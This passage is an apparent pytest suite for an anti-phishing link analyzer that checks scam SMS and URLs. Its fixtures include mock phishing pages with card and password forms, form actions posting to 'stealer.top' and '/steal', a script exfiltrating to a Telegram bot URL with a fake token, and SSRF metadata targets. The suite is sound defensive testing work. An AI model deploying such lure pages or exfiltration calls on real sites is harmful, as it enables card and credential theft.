"""防詐騙規則、簡訊網址抽取、RDAP/WHOIS 解析與 AI 驗證的單元測試套件。"""

from __future__ import annotations

from analyzer.input_parser import parse_user_input
from analyzer.models import RULE_IDS
from analyzer.reputation import _parse_iso_or_whois_date, check_domain_reputation
from analyzer.rules import evaluate_all_rules
from analyzer.rules.content_intent import (
    check_scm_08_brand_impersonation,
    check_scm_09_credit_card_form,
    check_scm_10_credential_otp_form,
    check_scm_11_scam_copy_urgency,
    check_scm_12_social_funnel,
    check_scm_13_dangerous_download,
    check_scm_14_tls_and_exfiltration,
)
from analyzer.rules.domain_intel import (
    check_scm_01_domain_age,
    check_scm_02_threat_intel,
    check_scm_03_tld_and_hosting,
)
from analyzer.rules.url_structure import (
    check_scm_04_idn_homograph,
    check_scm_05_brand_typosquatting,
    check_scm_06_subdomain_ip_port,
    check_scm_07_shortener_and_redirects,
)
from analyzer.scanner import redact_set_cookie, redact_url


def test_rule_count_and_order() -> None:
    dummy = {
        "input_mode": "url_only",
        "scan": {"final_url": "https://example.com", "dom_summary": {}},
        "domain_intel": {"domain_age_days": 1000, "overall_verdict": "SAFE", "answered_sources_count": 2},
    }
    findings = evaluate_all_rules(dummy)
    assert tuple(f.rule_id for f in findings) == RULE_IDS
    assert len(findings) == 14


def test_sms_and_email_input_parser() -> None:
    # 1. 整則簡訊含省略協定的短網址與中文標點
    sms = "【中華郵政】您的包裹無法投遞，請立即確認並補繳運費 reurl.cc/9vK2xX，逾期退回。"
    parsed = parse_user_input(sms)
    assert parsed.input_mode == "message_with_url"
    assert parsed.primary_url == "https://reurl.cc/9vK2xX"
    assert "中華郵政" in parsed.message_text

    # 2. 單純網址（不含訊息文字）
    u_only = parse_user_input("https://zhfju.github.io/personal-resume/articles")
    assert u_only.input_mode == "url_only"
    assert u_only.primary_url == "https://zhfju.github.io/personal-resume/articles"
    assert u_only.message_text == ""

    # 3. 純文字詐騙簡訊（無網址）
    txt_only = parse_user_input("恭喜您獲選飆股VIP，請立即加 LINE ID: vip888 聯繫老師領取免費名單")
    assert txt_only.input_mode == "message_only"
    assert txt_only.primary_url is None


def test_domain_age_and_date_parser() -> None:
    dt_rdap = _parse_iso_or_whois_date("1997-09-15T04:00:00Z")
    assert dt_rdap is not None and dt_rdap.year == 1997
    dt_twnic = _parse_iso_or_whois_date("2000-01-01 00:00:00 (UTC+8)")
    assert dt_twnic is not None and dt_twnic.year == 2000

    assert check_scm_01_domain_age({"scan": {"final_url": "https://a.top"}, "domain_intel": {"domain_age_days": 5}}).verdict == "FAIL"
    assert check_scm_01_domain_age({"scan": {"final_url": "https://a.com"}, "domain_intel": {"domain_age_days": 90}}).verdict == "UNKNOWN"
    assert check_scm_01_domain_age({"scan": {"final_url": "https://a.com"}, "domain_intel": {"domain_age_days": 500}}).verdict == "PASS"


def test_scm_02_03_domain_intel_and_hosting() -> None:
    assert check_scm_02_threat_intel({"scan": {"final_url": "https://a.com"}, "domain_intel": {"overall_verdict": "MALICIOUS", "malicious_sources": ["OpenPhish"]}}).verdict == "FAIL"
    assert check_scm_02_threat_intel({"scan": {"final_url": "https://a.com"}, "domain_intel": {"overall_verdict": "UNKNOWN", "answered_sources_count": 0}}).verdict == "UNKNOWN"
    assert check_scm_02_threat_intel({"scan": {"final_url": "https://a.com"}, "domain_intel": {"overall_verdict": "SAFE", "answered_sources_count": 3}}).verdict == "PASS"

    assert check_scm_03_tld_and_hosting({"scan": {"final_url": "https://pay-bill.top"}}).verdict == "FAIL"
    assert check_scm_03_tld_and_hosting({"scan": {"final_url": "https://phish.trycloudflare.com"}}).verdict == "FAIL"
    # 免費平台無敏感表單不誤判
    assert check_scm_03_tld_and_hosting({"scan": {"final_url": "https://zhfju.github.io/articles", "dom_summary": {"input_fields": [{"type": "search", "name": "q"}]}}}).verdict == "PASS"
    # 免費平台含密碼/卡號則判 FAIL
    assert check_scm_03_tld_and_hosting({"scan": {"final_url": "https://login-fake.pages.dev", "dom_summary": {"input_fields": [{"type": "password", "name": "pw"}]}}}).verdict == "FAIL"


def test_scm_04_to_07_url_structure() -> None:
    # SCM-04 Punycode 同形異字
    assert check_scm_04_idn_homograph({"scan": {"final_url": "https://xn--gogle-jye.com"}}).verdict == "FAIL"
    assert check_scm_04_idn_homograph({"scan": {"final_url": "https://www.google.com"}}).verdict == "PASS"

    # SCM-05 品牌混淆
    assert check_scm_05_brand_typosquatting({"scan": {"final_url": "https://twpost-pay.com"}}).verdict == "FAIL"
    assert check_scm_05_brand_typosquatting({"scan": {"final_url": "https://esunbamk.com"}}).verdict == "FAIL"
    assert check_scm_05_brand_typosquatting({"scan": {"final_url": "https://www.post.gov.tw"}}).verdict == "PASS"

    # SCM-06 @欺騙、子網域掩護、純 IP、異常埠
    assert check_scm_06_subdomain_ip_port({"scan": {"final_url": "https://post.gov.tw@evil.com"}}).verdict == "FAIL"
    assert check_scm_06_subdomain_ip_port({"scan": {"final_url": "https://post.gov.tw.evil-pay.com"}}).verdict == "FAIL"
    assert check_scm_06_subdomain_ip_port({"scan": {"final_url": "http://203.0.113.10/login"}}).verdict == "FAIL"
    assert check_scm_06_subdomain_ip_port({"scan": {"final_url": "https://example.com:8443/pay"}}).verdict == "FAIL"

    # SCM-07 短網址與跳轉
    assert check_scm_07_shortener_and_redirects({"scan": {"input_url": "https://reurl.cc/xyz", "final_url": "https://evil-pay.com"}}).verdict == "FAIL"
    assert check_scm_07_shortener_and_redirects({"scan": {"input_url": "https://reurl.cc/xyz", "final_url": "https://www.post.gov.tw"}}).verdict == "UNKNOWN"


def test_scm_08_to_14_content_and_intent() -> None:
    # SCM-08 品牌宣稱與新聞文章免誤判
    assert check_scm_08_brand_impersonation({"scan": {"final_url": "https://evil.com", "dom_summary": {"title": "中華郵政全球資訊網", "buttons_text": ["立即繳費"]}}}).verdict == "FAIL"
    assert check_scm_08_brand_impersonation({"scan": {"final_url": "https://news.example.com", "dom_summary": {"title": "中華郵政防詐提醒民眾新聞報導", "buttons_text": []}}}).verdict == "PASS"

    # SCM-09 信用卡欄位（不誤抓搜尋框）
    assert check_scm_09_credit_card_form({"scan": {"final_url": "https://evil.com", "dom_summary": {"input_fields": [{"type": "text", "name": "card_number", "label": "信用卡號"}]}}}).verdict == "FAIL"
    assert check_scm_09_credit_card_form({"scan": {"final_url": "https://blog.com", "dom_summary": {"input_fields": [{"type": "search", "name": "q", "placeholder": "搜尋卡片"}]}}}).verdict == "PASS"

    # SCM-10 帳密與 OTP（排除單純圖形驗證碼）
    assert check_scm_10_credential_otp_form({"scan": {"final_url": "https://new-site.com", "dom_summary": {"input_fields": [{"type": "text", "name": "otp", "label": "簡訊驗證碼"}]}}, "domain_intel": {"domain_age_days": 10}}).verdict == "FAIL"
    assert check_scm_10_credential_otp_form({"scan": {"final_url": "https://normal.com", "dom_summary": {"input_fields": [{"type": "text", "name": "captcha", "label": "圖形驗證碼"}]}}, "domain_intel": {"domain_age_days": 1000}}).verdict == "PASS"

    # SCM-11 話術與 SCM-12 LINE 導流（包含純文字模式）
    msg_ctx = {"input_mode": "message_only", "message_text": "您的包裹地址不詳，請點擊加入 LINE 聯繫專員補繳運費", "scan": {}}
    assert check_scm_11_scam_copy_urgency(msg_ctx).verdict == "FAIL"
    assert check_scm_12_social_funnel(msg_ctx).verdict == "FAIL"

    # SCM-13 APK 下載誘導
    assert check_scm_13_dangerous_download({"scan": {"final_url": "https://evil.com/dl", "dom_summary": {"download_links": [{"href": "https://evil.com/bill.apk", "text": "下載帳單"}]}}}).verdict == "FAIL"

    # SCM-14 憑證異常與跨網域表單外送
    assert check_scm_14_tls_and_exfiltration({"scan": {"final_url": "https://evil.com", "tls_valid": False, "dom_summary": {}}}).verdict == "FAIL"
    assert check_scm_14_tls_and_exfiltration({"scan": {"final_url": "https://hacked.com/login", "tls_valid": True, "dom_summary": {"input_fields": [{"type": "password", "name": "pw"}], "forms": [{"action": "https://stealer.top/collect", "has_password": True}]}}}).verdict == "FAIL"


def test_redaction_and_local_reputation_skip() -> None:
    assert redact_set_cookie("sid=secret; HttpOnly") == "sid=<REDACTED>; HttpOnly"
    assert redact_url("https://a.com/cb?token=secret123&x=1") == "https://a.com/cb?token=<REDACTED>&x=1"

    blocks, intel = check_domain_reputation("http://127.0.0.1:8765/official-post")
    assert len(blocks) == 5
    assert all(b.verdict == "LOCAL" for b in blocks)
    assert intel["overall_verdict"] == "LOCAL"


def test_llm_report_validation_and_multimodal_dispatch(monkeypatch) -> None:
    from analyzer.llm import generate_security_report

    analysis = {
        "input_mode": "message_with_url",
        "message_text": "【中華郵政】包裹無法投遞請補繳運費 https://reurl.cc/fake99",
        "audit_completeness": "COMPLETE",
        "scan": {
            "input_url": "https://reurl.cc/fake99",
            "final_url": "https://tw-post-pay.top/confirm",
            "screenshot_b64": "ZmFrZWltYWdl",
            "screenshot_mime": "image/jpeg",
            "dom_summary": {"title": "中華郵政全球資訊網"},
        },
        "domain_intel": {"domain_age_days": 3, "creation_date": "2026-12-10"},
        "summary": {"FAIL": 3, "PASS": 11, "UNKNOWN": 0, "N/A": 0},
        "findings": [
            {
                "rule_id": "SCM-01",
                "title": "網域註冊天數",
                "verdict": "FAIL",
                "severity": "high",
                "reason": "網域僅註冊 3 天",
                "evidence": ["註冊日 2026-12-10"],
                "static_explanation": "固定說明不應洩漏給 LLM",
            }
        ],
    }

    captured: dict = {}

    def mock_call_llm_json(system_prompt, user_prompt, provider="auto", model=None, timeout=45.0, image_b64=None, image_mime=None):
        captured["user_prompt"] = user_prompt
        captured["image_b64"] = image_b64
        return (
            {
                "overall_risk_level": "HIGH",
                "verdict_headline": "新註冊網域假冒中華郵政並索取信用卡",
                "summary": "網域才剛註冊 3 天，且透過短網址跳轉至假冒郵局的 .top 網域。",
                "visual_observation": "截圖畫面模仿中華郵政版面。",
                "recommended_action": "立即關閉分頁，切勿輸入卡號。",
                "finding_explanations": {
                    "SCM-01": {"reason": "該網域僅註冊 3 天。", "advice": "不要信任免洗新網域。"}
                },
            },
            {"provider": "gemini", "model": "gemini-3-flash-preview", "multimodal_used": True, "elapsed_sec": 1.2},
        )

    monkeypatch.setattr("analyzer.llm.call_llm_json", mock_call_llm_json)
    report = generate_security_report(analysis, provider="auto")

    assert "固定說明不應洩漏給 LLM" not in captured["user_prompt"]
    assert "ZmFrZWltYWdl" not in captured["user_prompt"]
    assert captured["image_b64"] == "ZmFrZWltYWdl"
    assert report["validation"]["all_citations_valid"] is True
    assert report["meta"]["multimodal_used"] is True


def test_scm_12_no_false_positive_on_blog_topic() -> None:
    blog_ctx = {
        "input_mode": "url_only",
        "scan": {
            "final_url": "https://zhfju.github.io/personal-resume/articles",
            "status_code": 404,
            "content_type": "text/html",
            "dom_summary": {
                "title": "文章｜個人網站",
                "visible_text": "Muse 體驗：授權、瀏覽器架構與 Telegram Bot。今天學習怎麼把權限與防濫用補齊。" + (" x" * 80),
                "social_links": [],
            },
        },
    }
    assert check_scm_12_social_funnel(blog_ctx).verdict == "PASS"


def test_spa_404_audit_completeness() -> None:
    from analyzer.engine import determine_audit_completeness

    spa_404 = {
        "status_code": 404,
        "content_type": "text/html",
        "dom_summary": {
            "title": "文章｜zhou",
            "visible_text": "這是一篇正常渲染的單頁應用文章列表頁面內容。" * 10,
        },
    }
    comp, _ = determine_audit_completeness(spa_404)
    assert comp == "COMPLETE"

    real_404 = {
        "status_code": 404,
        "content_type": "text/html",
        "dom_summary": {"title": "404 Not Found", "visible_text": "Page not found."},
    }
    comp2, _ = determine_audit_completeness(real_404)
    assert comp2 == "LIMITED"


def test_multi_url_risk_priority_sorting() -> None:
    sms = (
        "【國泰防詐提醒】請認明官方網站 https://www.cathaybk.com.tw ，"
        "帳單異常請點擊 https://reurl.cc/abc123 或直接前往 https://tw-post-pay.top/bill 驗證。"
    )
    parsed = parse_user_input(sms)
    assert parsed.input_mode == "message_with_url"
    assert len(parsed.extracted_urls) == 3
    # 高風險免洗 TLD + 品牌冒充最優先，其次短網址，最後才是官方網域
    assert parsed.extracted_urls[0] == "https://tw-post-pay.top/bill"
    assert parsed.extracted_urls[1] == "https://reurl.cc/abc123"
    assert parsed.extracted_urls[2] == "https://www.cathaybk.com.tw"
    assert parsed.primary_url == parsed.extracted_urls[0]


def test_waf_official_and_ovev_verdict_calibration() -> None:
    from analyzer.engine import compute_verdict_overview
    from analyzer.models import Finding

    pass_finding = Finding(
        rule_id="SCM-01",
        title="網域註冊天數",
        category="domain_intel",
        severity="high",
        verdict="PASS",
        reason="註冊超過 10 年",
    )
    unknown_finding = Finding(
        rule_id="SCM-08",
        title="品牌冒充",
        category="content_intent",
        severity="high",
        verdict="UNKNOWN",
        reason="頁面受限無法讀取",
    )
    findings = [pass_finding.to_dict(), unknown_finding.to_dict()]

    # 1. 官方老網域遇 WAF 封鎖 (LIMITED / FAILED) -> 降為 LOW
    ov_official = compute_verdict_overview(
        findings,
        audit_completeness="LIMITED",
        domain_intel={"domain_age_days": 8000, "overall_verdict": "SAFE", "https_certificate": {}},
        scan_data={"final_url": "https://www.taipower.com.tw/", "tls_valid": True},
    )
    assert ov_official["risk_level"] == "LOW"
    assert "正式機構網域" in ov_official["headline"]

    # 2. 不在白名單內但持有 OV/EV 實名憑證組織之老網域遇 WAF -> 降為 LOW
    ov_cert_org = compute_verdict_overview(
        findings,
        audit_completeness="FAILED",
        domain_intel={
            "domain_age_days": 5000,
            "overall_verdict": "SAFE",
            "https_certificate": {"subject_org": "Example Commercial Bank Co., Ltd."},
        },
        scan_data={"final_url": "https://www.examplebank.com/", "tls_valid": True},
    )
    assert ov_cert_org["risk_level"] == "LOW"
    assert "Example Commercial Bank Co., Ltd." in ov_cert_org["headline"]

    # 3. 未知一般新站（90 天、無 OV/EV 實名憑證）遇 WAF 阻擋 -> 維持 MEDIUM 警戒
    ov_unknown = compute_verdict_overview(
        findings,
        audit_completeness="LIMITED",
        domain_intel={"domain_age_days": 90, "overall_verdict": "SAFE", "https_certificate": {}},
        scan_data={"final_url": "https://mystery-portal.com/", "tls_valid": True},
    )
    assert ov_unknown["risk_level"] == "MEDIUM"


def test_cloud_run_ssrf_and_rate_limit_hardening(monkeypatch) -> None:
    from types import SimpleNamespace
    import pytest
    from fastapi import HTTPException
    import app as web_app
    from analyzer.url_guard import is_public_ip, validate_url

    # 1. 雲端 Metadata 與 IPv4-mapped IPv6 SSRF 防護
    assert is_public_ip("169.254.169.254") is False
    assert is_public_ip("::ffff:169.254.169.254") is False
    assert is_public_ip("::ffff:127.0.0.1") is False
    ok_meta, reason_meta = validate_url("http://metadata.google.internal/computeMetadata/v1/")
    assert ok_meta is False and "內部" in (reason_meta or "")

    # 2. /healthz 路由存在與滑動視窗 IP 頻率限制
    route_paths = {getattr(r, "path", "") for r in web_app.app.routes}
    assert "/healthz" in route_paths

    fake_req = SimpleNamespace(
        headers={"x-forwarded-for": "203.0.113.55, 10.0.0.1"},
        client=SimpleNamespace(host="203.0.113.55"),
    )
    web_app._rate_buckets.clear()
    try:
        web_app._check_rate_limit(fake_req, "analyze", 2)
        web_app._check_rate_limit(fake_req, "analyze", 2)
        with pytest.raises(HTTPException) as exc_info:
            web_app._check_rate_limit(fake_req, "analyze", 2)
        assert exc_info.value.status_code == 429
    finally:
        web_app._rate_buckets.clear()


def test_dual_auth_unlock_and_api_key_gating(monkeypatch) -> None:
    import hashlib
    from types import SimpleNamespace
    import pytest
    from fastapi import HTTPException
    from analyzer import auth
    from analyzer.reputation import ReputationBlock, check_domain_reputation
    import app as web_app

    # 模擬設定圖片金鑰 SHA-256 與 PBKDF2 通關密語
    secret_img = b"\x89PNG\r\n\x1a\nFAKE_KEY_IMAGE_BYTES_2026"
    img_hash = hashlib.sha256(secret_img).hexdigest()
    pass_hash = auth.make_passphrase_hash("MyUltraSecret!2026")

    monkeypatch.setenv("ACCESS_FILE_HASH", img_hash)
    monkeypatch.setenv("ACCESS_PASS_HASH", pass_hash)
    monkeypatch.delenv("ACCESS_PASSPHRASE", raising=False)

    assert auth.is_lock_enabled() is True
    assert auth.verify_file_sha256(img_hash) is True
    assert auth.verify_file_sha256(hashlib.sha256(secret_img + b"x").hexdigest()) is False
    assert auth.verify_passphrase("MyUltraSecret!2026") is True
    assert auth.verify_passphrase("wrong-password") is False

    # 驗證 HMAC Session Token 正常與竄改防護
    token = auth.create_session_token(ttl_sec=600)
    assert auth.verify_session_token(token) is True
    assert auth.verify_session_token(token[:-2] + "ff") is False

    # 驗證未解鎖時 allow_api_keys=False 絕不呼叫 Safe Browsing 與 VirusTotal
    called: list[str] = []

    def fail_if_called(*args, **kwargs):
        called.append("paid_api_called")
        raise AssertionError("未解鎖狀態不應呼叫付費/金鑰 API")

    dummy_free = lambda *a, **kw: ReputationBlock(
        provider_id="dummy",
        provider_name="DummyFree",
        category="scheme_a_free",
        verdict="SAFE",
        badge_text="未攔截",
        detail="ok",
        checked_domain="example.com",
    )
    monkeypatch.setattr("analyzer.reputation.check_cloudflare_security_dns", dummy_free)
    monkeypatch.setattr("analyzer.reputation.check_quad9_dns", dummy_free)
    monkeypatch.setattr("analyzer.reputation.check_openphish_feed", dummy_free)
    monkeypatch.setattr("analyzer.reputation.lookup_domain_registration", lambda *a, **kw: {"creation_date": "2000-01-01", "domain_age_days": 9000})
    monkeypatch.setattr("analyzer.reputation.inspect_tls_certificate", lambda *a, **kw: None)
    monkeypatch.setattr("analyzer.reputation.check_google_safe_browsing", fail_if_called)
    monkeypatch.setattr("analyzer.reputation.check_virustotal_domain", fail_if_called)

    blocks, _ = check_domain_reputation("https://example.com", allow_api_keys=False)
    assert called == []
    by_id = {b.provider_id: b for b in blocks}
    assert by_id["google_safe_browsing"].verdict == "SKIPPED"
    assert by_id["google_safe_browsing"].badge_text == "需解鎖"
    assert by_id["virustotal"].verdict == "SKIPPED"
    assert by_id["virustotal"].badge_text == "需解鎖"

    # 驗證防暴力破解鎖定機制（6 次失敗後第 7 次鎖定 429）
    fake_req = SimpleNamespace(headers={}, client=SimpleNamespace(host="198.51.100.22"))
    web_app._auth_fail_buckets.clear()
    try:
        for _ in range(web_app.AUTH_MAX_FAILURES_PER_15MIN):
            web_app._check_auth_lockout(fake_req)
            web_app._record_auth_failure(fake_req)
        with pytest.raises(HTTPException) as exc_info:
            web_app._check_auth_lockout(fake_req)
        assert exc_info.value.status_code == 429
    finally:
        web_app._auth_fail_buckets.clear()


def test_scanner_sandbox_args_and_header_redaction(monkeypatch) -> None:
    from analyzer.scanner import (
        _chromium_launch_args,
        redact_response_headers,
        redact_set_cookie_header,
        redact_urls_in_text,
    )

    # 1. 本機預設保留 Chromium 原生沙盒；容器／Cloud Run 才加上 --no-sandbox
    monkeypatch.delenv("K_SERVICE", raising=False)
    monkeypatch.delenv("PLAYWRIGHT_NO_SANDBOX", raising=False)
    monkeypatch.setattr("analyzer.scanner.Path.exists", lambda self: False)
    assert "--no-sandbox" not in _chromium_launch_args()

    monkeypatch.setenv("K_SERVICE", "link-inspector")
    cloud_args = _chromium_launch_args()
    assert "--no-sandbox" in cloud_args
    assert "--disable-setuid-sandbox" in cloud_args

    # 2. 多筆 Set-Cookie 與 Location 回應標頭遮罩
    multi_cookie = "sid=secretA; HttpOnly\ncsrftoken=secretB; SameSite=Lax"
    redacted_cookie = redact_set_cookie_header(multi_cookie)
    assert "secretA" not in redacted_cookie and "secretB" not in redacted_cookie
    assert "sid=<REDACTED>; HttpOnly" in redacted_cookie

    hdrs = redact_response_headers({
        "set-cookie": multi_cookie,
        "location": "https://example.com/next?token=tok123&page=2",
        "x-debug": "Bearer abcdefghijklmnopqrstuvwx1234",
    })
    assert "secretA" not in hdrs["set-cookie"]
    assert "tok123" not in hdrs["location"] and "token=<REDACTED>" in hdrs["location"]
    assert "abcdefghijklmnopqrstuvwx1234" not in hdrs["x-debug"]

    # 3. 簡訊文字內完整網址、裸網址與內嵌密鑰一律遮罩且冪等
    raw_msg = "請點 https://a.com/x?token=s1&ok=1 或 b.com/y?password=pw2 驗證 Bearer 1234567890abcdefghij1234"
    masked = redact_urls_in_text(raw_msg)
    assert "s1" not in masked and "pw2" not in masked and "1234567890abcdefghij1234" not in masked
    assert "token=<REDACTED>" in masked and "password=<REDACTED>" in masked
    assert redact_urls_in_text(masked) == masked


def test_engine_redacts_message_and_handles_redacted_override(monkeypatch) -> None:
    from analyzer.engine import analyze_input
    from analyzer.reputation import ReputationBlock

    scanned_urls: list[str] = []

    def fake_scan(url, **kwargs):
        scanned_urls.append(url)
        return {
            "input_url": "https://b.example/go?session=<REDACTED>",
            "raw_input_url": url,
            "final_url": "https://b.example/go?session=<REDACTED>",
            "raw_final_url": url,
            "status_code": 200,
            "content_type": "text/html",
            "tls_valid": True,
            "redirect_chain": [],
            "response_headers": {},
            "blocked_requests": [],
            "download_triggered": None,
            "dom_summary": {"title": "測試頁", "visible_text": "正常文字"},
            "screenshot_b64": None,
            "screenshot_mime": None,
            "simulated_intel": None,
            "error": None,
        }

    def fake_rep(*args, **kwargs):
        block = ReputationBlock(
            provider_id="dummy",
            provider_name="Dummy",
            category="scheme_a_free",
            verdict="SAFE",
            badge_text="未攔截",
            detail="ok",
            checked_domain="b.example",
        )
        return [block], {"overall_verdict": "SAFE", "answered_sources_count": 1, "domain_age_days": 500}

    monkeypatch.setattr("analyzer.engine.scan_url", fake_scan)
    monkeypatch.setattr("analyzer.engine.check_domain_reputation", fake_rep)

    sms = "連結一 https://a.example/x?token=topsecret1 與連結二 https://b.example/go?session=topsecret2 請查看"
    res = analyze_input(sms, target_url_override="https://b.example/go?session=<REDACTED>")

    # 應成功還原原始網址給 scanner，但回傳結果全數遮罩
    assert scanned_urls == ["https://b.example/go?session=topsecret2"]
    assert "topsecret1" not in res["message_text"]
    assert "topsecret2" not in res["message_text"]
    assert all("topsecret" not in u for u in res["extracted_urls"])
    assert "topsecret2" not in res["selected_url"]

    # SCM-01 純 IP 提示文字確認準確
    ip_finding = check_scm_01_domain_age({"scan": {"final_url": "http://203.0.113.10/login"}})
    assert ip_finding.verdict == "N/A"
    assert "純 IP" in ip_finding.reason


def test_config_reputation_apis_and_locked_ollama_report(monkeypatch, tmp_path) -> None:
    from types import SimpleNamespace
    import pytest
    from fastapi import HTTPException
    import app as web_app

    monkeypatch.setattr("analyzer.reputation._PROJECT_ROOT", tmp_path)
    monkeypatch.setenv("ACCESS_PASSPHRASE", "DemoLock#2026")
    monkeypatch.delenv("ACCESS_FILE_HASH", raising=False)
    monkeypatch.delenv("ACCESS_PASS_HASH", raising=False)
    monkeypatch.setenv("GEMINI_API_KEY", "AIzaFakeKeyForUnitTestOnly123456789012345")
    monkeypatch.delenv("GOOGLE_AI_STUDIO_API_KEY", raising=False)
    monkeypatch.delenv("GROQ_API_KEY", raising=False)
    monkeypatch.setenv("GOOGLE_SAFE_BROWSING_API_KEY", "fake-gsb-key")
    monkeypatch.delenv("GOOGLE_SAFE_BROWSING_KEY", raising=False)
    monkeypatch.delenv("VIRUSTOTAL_API_KEY", raising=False)
    monkeypatch.delenv("VIRUSTOTAL_KEY", raising=False)
    monkeypatch.setattr(web_app, "_ollama_available", lambda: True)

    endpoints = {getattr(r, "path", ""): getattr(r, "endpoint", None) for r in web_app.app.routes}
    fake_req = SimpleNamespace(cookies={}, headers={}, client=SimpleNamespace(host="127.0.0.1"))

    cfg = endpoints["/api/config"](fake_req)
    assert cfg["llm"] == {"gemini": True, "groq": False, "ollama": True}
    assert cfg["reputation_apis"] == {"google_safe_browsing": True, "virustotal": False}
    assert cfg["auth"]["lock_enabled"] is True
    assert cfg["auth"]["unlocked"] is False

    # 未解鎖狀態下連 ollama 呼叫 /api/report 也應被鎖定（與前端一致回 403）
    with pytest.raises(HTTPException) as exc_info:
        endpoints["/api/report"](web_app.ReportRequest(analysis_id="0" * 32, provider="ollama"), fake_req)
    assert exc_info.value.status_code == 403


def _start_ephemeral_test_http(routes: dict[str, tuple[int, dict[str, str], str]]):
    from http.server import BaseHTTPRequestHandler, HTTPServer
    import threading

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:
            path = self.path.split("?", 1)[0]
            status, headers, body = routes.get(path, (404, {}, "<h1>404</h1>"))
            self.send_response(status)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            for k, v in headers.items():
                self.send_header(k, v)
            self.end_headers()
            self.wfile.write(body.encode("utf-8"))

        def log_message(self, format: str, *args) -> None:
            pass

    server = HTTPServer(("127.0.0.1", 0), Handler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    return server, server.server_address[1]


def test_scanner_delayed_redirect_and_meta_refresh_convergence() -> None:
    from analyzer.engine import analyze_url

    decoy_text = "系統正在為您進行連線環境安全核對，請稍候片刻切勿關閉瀏覽視窗，核對完成後將自動帶您前往中華郵政包裹查詢系統。" * 2
    routes = {
        "/decoy-js": (
            200,
            {},
            f"<!DOCTYPE html><html><head><title>安全連線驗證</title></head><body><p>{decoy_text}</p>"
            "<script>setTimeout(() => { window.location.href = '/landed-card'; }, 1500);</script></body></html>",
        ),
        "/meta-slow": (
            200,
            {},
            "<!DOCTYPE html><html><head><meta http-equiv='refresh' content='8;url=/landed-card'>"
            "<title>跳轉中</title></head><body><p>將於數秒後自動跳轉，請稍候...</p></body></html>",
        ),
        "/landed-card": (
            200,
            {},
            "<!DOCTYPE html><html lang='zh-Hant'><head><title>中華郵政包裹查詢</title></head><body>"
            "<h1>補繳運費</h1><form action='/collect' method='POST'>"
            "<input name='card_number' placeholder='信用卡卡號'></form></body></html>",
        ),
    }
    server, port = _start_ephemeral_test_http(routes)
    try:
        res_js = analyze_url(f"http://127.0.0.1:{port}/decoy-js", allow_local=True, capture_screenshot=False)
        assert res_js["scan"]["final_url"].endswith("/landed-card")
        assert any(f.get("name") == "card_number" for f in res_js["scan"]["dom_summary"]["input_fields"])
        assert {f["rule_id"]: f["verdict"] for f in res_js["findings"]}["SCM-09"] == "FAIL"

        res_meta = analyze_url(f"http://127.0.0.1:{port}/meta-slow", allow_local=True, capture_screenshot=False)
        assert res_meta["scan"]["final_url"].endswith("/landed-card")
        assert any(h.get("method") == "META_REFRESH" for h in res_meta["scan"]["redirect_chain"])
        assert {f["rule_id"]: f["verdict"] for f in res_meta["findings"]}["SCM-09"] == "FAIL"
    finally:
        server.shutdown()


def test_scanner_spa_async_render_iframe_and_shadow_dom() -> None:
    from analyzer.engine import analyze_url

    routes: dict[str, tuple[int, dict[str, str], str]] = {}
    server, port = _start_ephemeral_test_http(routes)
    routes["/spa-iframe"] = (
        200,
        {},
        "<!DOCTYPE html><html><head><title>帳戶驗證中心</title></head><body>"
        "<div id='app'>載入驗證介面中...</div>"
        "<script>"
        f"setTimeout(() => {{"
        f"  fetch('/spa-fragment').then(r => r.text()).then(() => {{"
        f"    const host = document.getElementById('app');"
        f"    const shadow = host.attachShadow({{mode: 'open'}});"
        f"    shadow.innerHTML = \"<input type='password' name='shadow_pwd' placeholder='請輸入密碼'>\";"
        f"    const ifr = document.createElement('iframe');"
        f"    ifr.src = 'http://localhost:{port}/iframe-card';"
        f"    ifr.width = '400'; ifr.height = '240';"
        f"    document.body.appendChild(ifr);"
        f"  }});"
        f"}}, 400);"
        "</script></body></html>",
    )
    routes["/spa-fragment"] = (200, {}, "ok")
    routes["/iframe-card"] = (
        200,
        {},
        "<!DOCTYPE html><html><body><form action='/steal' method='POST'>"
        "<label for='cvv'>安全碼</label><input id='cvv' name='card_cvv' autocomplete='cc-csc'>"
        "</form></body></html>",
    )

    try:
        res = analyze_url(f"http://127.0.0.1:{port}/spa-iframe", allow_local=True, capture_screenshot=False)
        dom = res["scan"]["dom_summary"]
        field_names = {f.get("name") for f in dom["input_fields"]}
        assert "shadow_pwd" in field_names
        assert "card_cvv" in field_names
        assert any(fr.get("cross_origin") is True for fr in dom.get("iframe_sources") or [])
        verdicts = {f["rule_id"]: f["verdict"] for f in res["findings"]}
        assert verdicts["SCM-09"] == "FAIL"
        assert verdicts["SCM-14"] == "FAIL"
    finally:
        server.shutdown()


def test_scanner_telegram_exfil_redaction_and_dual_focus_screenshot() -> None:
    from analyzer.engine import analyze_url
    from analyzer.scanner import scrub_text_secrets

    raw_bot_url = "https://api.telegram.org/bot987654321:AAFakeSecretTokenXYZ123456/sendMessage"
    masked = scrub_text_secrets(raw_bot_url)
    assert "AAFakeSecretTokenXYZ123456" not in masked
    assert "<REDACTED>" in masked
    assert scrub_text_secrets(masked) == masked

    routes = {
        "/tg-long": (
            200,
            {},
            "<!DOCTYPE html><html><head><title>會員紅利兌換</title></head><body>"
            "<div style='height:1250px;padding:24px;'>活動說明：請往下滑動填寫領取資訊。</div>"
            "<div><label for='cc'>信用卡號</label><input id='cc' name='card_number' placeholder='請輸入卡號'></div>"
            f"<script>function sendIt(){{ fetch('{raw_bot_url}', {{method:'POST', body:'x'}}); }}</script>"
            "</body></html>",
        ),
    }
    server, port = _start_ephemeral_test_http(routes)
    try:
        res = analyze_url(f"http://127.0.0.1:{port}/tg-long", allow_local=True, capture_screenshot=True)
        scan = res["scan"]
        endpoints = scan["dom_summary"].get("suspicious_endpoints") or []
        assert any(ep.get("kind") == "telegram_bot" and "<REDACTED>" in ep.get("endpoint", "") for ep in endpoints)
        assert all("AAFakeSecretTokenXYZ123456" not in ep.get("endpoint", "") for ep in endpoints)
        assert scan.get("screenshot_b64")
        assert scan.get("focus_screenshot_b64")
        assert scan["focus_screenshot_b64"] != scan["screenshot_b64"]
        assert {f["rule_id"]: f["verdict"] for f in res["findings"]}["SCM-14"] == "FAIL"
    finally:
        server.shutdown()


def test_scanner_cta_step2_probe_and_captcha_safety_gate() -> None:
    from analyzer.engine import analyze_url

    routes = {
        "/cta-lure": (
            200,
            {},
